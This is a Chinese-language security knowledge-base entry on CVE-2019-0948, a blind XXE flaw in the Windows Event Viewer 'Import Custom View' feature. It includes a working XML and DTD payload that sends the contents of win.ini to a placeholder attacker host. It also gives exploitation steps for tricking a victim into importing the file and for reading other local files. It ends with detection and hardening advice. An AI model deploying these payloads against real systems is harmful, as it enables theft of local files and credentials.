---
id: web-generic-xxe-msc-eventviewer-customview-import-oob-file-exfil
title: Windows 事件查看器「Import Custom View」的 XML 解析器未禁外部实体：外部 DTD 参数实体把本地文件（win.ini）拼进 HTTP GET 路径外带（CVE-2019-0948）
type: scenario
domain: web
path: web/generic/xxe
technique: eventviewer-customview-import-xxe-oob-exfil
tags:
- web
- xxe
- oob
- windows
- mmc
- eventviewer
- custom-view
- cve-2019-0948
- file-read
cve:
- CVE-2019-0948
severity: high
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1307
  verified_at: '2026-12-15T19:56:11+08:00'
  notes: 已对照原文与截图核对：Event Viewer(Local) Action→Import Custom View、Xml (Event Viewer Custom View) 文件类型、xml.xml 的两个参数实体（file:///C:\\Windows\\win.ini 与外部 xml.dtd）与 %dtd;/%send;、xml.dtd 的 &#x25; send SYSTEM 外部实体定义、ngrok 日志出现 GET /xml.dtd 200 OK 与含 win.ini 内容的 GET 请求均与原文一致。affected_versions 未设（原文只说 2019-06-11 补丁修复，无版本区间）。
url: /docs/web/generic/xxe/web-generic-xxe-msc-eventviewer-customview-import-oob-file-exfil/
draft: false
kb_aliases:
- 事件查看器 Import Custom View XXE
- MMC Event Viewer 自定义视图 XXE
- EventViewer Custom View 文件外带
- win.ini XXE 外带
- CVE-2019-0948 XXE
- Import Custom View xml 外部实体
---

## 一句话结论

MMC 集成 Event Viewer snap-in 的「Action → Import Custom View」会解析用户选中的自定义视图 XML；该定制视图功能的 XML parser 配置不当、允许 DOCTYPE 外部实体。攻击者给受害者一个 XML：`<!ENTITY % remote SYSTEM "file:///C:\\Windows\\win.ini">` 加 `<!ENTITY % dtd SYSTEM "https://attacker/xml.dtd">`，体内执行 `%dtd;%send;`；攻击者服务器上的外部 DTD（`<!ENTITY % all "<!ENTITY &#x25; send SYSTEM 'https://attacker/%remote;'>">%all;`）借参数实体把 win.ini 内容嵌进 HTTP GET 的 URL 路径——受害者一旦导入该 XML，本地文件内容就以 `GET /; for 16-bit app support @[fonts]...` 的形式发到攻击者服务器（CVE-2019-0948 的 XXE 部分，`%remote` 可换任意本地/UNC 文件）。

## 原理

- **导入入口**：MMC 中 Event Viewer (Local) 的 Action 菜单有 `Import Custom View...`，文件对话框文件类型为 `Xml (Event Viewer Custom View ...)`。事件查看器的定制视图功能用 XML 描述筛选/视图，导入时交给 XML parser 解析。
- **解析器配置不当**：该 XML parser 未禁用 DOCTYPE 外部实体/外部 DTD（配置错误），因此用户所选 XML 中的外部实体声明会生效 → XXE。
- **OOB 外带（无回显）**：XML 内声明两个参数实体——`%remote` 指向本地文件 `file:///C:\Windows\win.ini`（`SYSTEM`），`%dtd` 指向攻击者托管的 `https://attacker/xml.dtd`，并在 DOCTYPE 内执行 `%dtd;` 与 `%send;`；xml.dtd 内容为 `<!ENTITY % all "<!ENTITY &#x25; send SYSTEM 'https://attacker/%remote;'>">%all;`（`&#x25;` 即 `%`，用于在实体声明里表示通用参数实体 `%send`）。解析器先拉取 xml.dtd，再解析 `%send` 时把 `%remote` 替换成 win.ini 的原文拼进 URL，向攻击者发起 `GET /{文件内容}`。
- **日志实证**：攻击者用 ngrok 起 HTTP 服务，日志先出现 `GET /xml.dtd 200 OK`，随后出现包含 win.ini 内容的请求（`GET /; for 16-bit app support @[fonts] @[extensions] @[mci extensions] @[files] @[Mail] @MAPI=1 ... 403 Forbidden`），文件名/内容被外带。
- **危害**：受害者本地任意文件读取（原文说"任何从受害者主机发送的文件都会发给攻击者"），可读 win.ini、配置、凭据等。

## 触发条件

- 未打 CVE-2019-0948（2019-06-11 补丁）修复的 Windows MMC/Event Viewer snap-in。
- 受害者被诱导在 MMC → Event Viewer → Action → Import Custom View 中选择攻击者提供的恶意 XML（需用户交互导入文件）。
- 解析器的外部 DTD/参数实体可用且受害主机能出网到攻击者 HTTP 服务器（无回显场景走 OOB）。
- 攻击者能托管 xml.dtd 并查看访问日志（如 ngrok/公网 VPS）。

## 利用步骤

1. 攻击者准备 `xml.xml`：`<?xml version="1.0" encoding="utf-8"?><!DOCTYPE rootag [ <!ENTITY % remote SYSTEM "file:///C:\\Windows\\win.ini"> <!ENTITY % dtd SYSTEM "https://attacker/xml.dtd"> %dtd; %send; ]>`（DOCTYPE 根名随意，如 rootag）。
2. 在攻击者 HTTP 服务器放置 `xml.dtd`：`<!ENTITY % all "<!ENTITY &#x25; send SYSTEM 'https://attacker/%remote;'>">%all;`，并打开访问日志/监听（原文用 ngrok 转发到本地 80）。
3. 把 xml.xml 发给受害者，诱使其打开 MMC → Event Viewer (Local) → Action → Import Custom View 并选中该 XML。
4. 解析器取回 `xml.dtd`（日志可见 `GET /xml.dtd 200 OK`），随后发起 `GET /<win.ini 内容>`；攻击者从访问日志/服务器日志读取被外带的文件内容。
5. 将 `%remote` 的 SYSTEM URI 换成其它本地文件（或 UNC 路径）即可读取其它目标文件（原文只演示 win.ini）。

## PoC

```xml
<?xml version="1.0" encoding="utf-8"?>
<!DOCTYPE rootag [
  <!ENTITY % remote SYSTEM "file:///C:\\Windows\\win.ini">
  <!ENTITY % dtd SYSTEM "https://attacker/xml.dtd">
  %dtd;
  %send;
]>
```

```dtd
<!ENTITY % all "<!ENTITY &#x25; send SYSTEM 'https://attacker/%remote;'>">
%all;
```

## 变体与关联

- 关联：[[web-generic-xxe-oob-exfil]]（盲 XXE OOB 外带的通用原理：外部 DTD 把文件内容拼进 URL/报错外带）；
- 关联：[[pentest-privilege-escalation-eventvwr-recentviews-binaryformatter-uac-bypass]]（同为 Event Viewer / eventvwr.msc 的本地解析面：那边是 RecentViews BinaryFormatter 反序列化 UAC 绕过，本卡是 Import Custom View 的 XXE 文件读取）；
- 关联：[[pentest-initial-access-msc-snapin-webview-url-xss-vbscript-ntlm]]（同 CVE-2019-0948 的 MMC 内嵌 WebView snap-in URL XSS 部分）；
- 变体：`%remote` 可换任意本地/UNC 路径；有回显场景可直接 in-band 读文件；外带上限受 URL 长度限制时可分块/改用 FTP 等协议。

## 检测与防御

- 修复：安装微软 2019-06-11 补丁（CVE-2019-0948）。
- 检测：邮件/IM 附件或可访问共享出现含 `<!DOCTYPE` + `<!ENTITY %`/`SYSTEM "file:///`/外部 `http(s)` DTD 的 .xml；`mmc.exe`/事件查看器导出进程发起对外 HTTP 请求（非正常更新）；Event Viewer 自定义视图导入操作审计（用户从非本地可信路径导入 .xml）。
- 加固：XML parser 禁用 DTD/外部实体（DTD 处理关闭、不允许外部 DTD/参数实体）；限制用户打开不可信 .xml；对 mmc.exe 网络出站做监控/限制，封禁不必要的出网通道。
